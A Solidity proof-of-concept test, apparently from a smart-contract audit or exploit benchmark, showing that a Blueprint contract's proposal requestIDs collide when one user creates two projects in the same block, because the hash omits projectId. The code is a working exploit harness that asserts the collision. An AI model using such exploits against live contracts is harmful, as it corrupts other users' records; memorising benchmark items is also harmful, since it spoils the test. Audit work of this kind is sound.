// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L11b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        // Requires two transactions landing in the same block (same block.timestamp)
        _impact("cond_specific_timing", 1);

        // Attacker: any user who can batch two calls in one block
        address attacker = address(0xBAD1D1);
        // Victim: an ordinary user whose script creates two projects in the same block
        address victim = address(0x5B11D1);
        // Third party: another user repeating the same pattern, showing it is systemic/repeatable
        address thirdUser = address(0x7B11D2);

        // createProjectID() itself is guarded ("projectId already exists"), but the
        // proposal requestID hash omits projectId (and serverURL), so two DIFFERENT
        // projects created in the same block by the same user silently collide.
        runCollision(attacker, keccak256("atk-projectA"), keccak256("atk-projectB"));
        runCollision(victim, keccak256("vic-projectA"), keccak256("vic-projectB"));
        runCollision(thirdUser, keccak256("third-projectA"), keccak256("third-projectB"));

        // 6 proposal requests were counted, but only 3 unique requestIDs exist onchain
        assertEq(blueprint.totalProposalRequest(), 6, "unexpected totalProposalRequest");
    }

    function runCollision(address user, bytes32 pidA, bytes32 pidB) private {
        string memory recParam = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1LCJtYXhfdGhyb3VnaHB1dCI6MjB9";
        string memory url = "https://app.crestal.network";

        vm.startPrank(user);
        bytes32 ridA = blueprint.createProjectIDAndProposalRequest(pidA, recParam, url);
        bytes32 ridB = blueprint.createProjectIDAndProposalRequest(pidB, recParam, url);
        vm.stopPrank();

        // Harmful outcome: two distinct projects silently share the identical requestID
        // (no revert, no guard). If IDs were made unique (nonce/salt), this assert fails.
        assertEq(ridA, ridB, "same-block requestIDs did not collide");

        (, bytes32 reqA,) = blueprint.getProjectInfo(pidA);
        (, bytes32 reqB,) = blueprint.getProjectInfo(pidB);
        assertEq(reqA, ridA, "project A requestID mismatch");
        assertEq(reqB, ridA, "project B requestID not aliased onto project A request");
    }
}
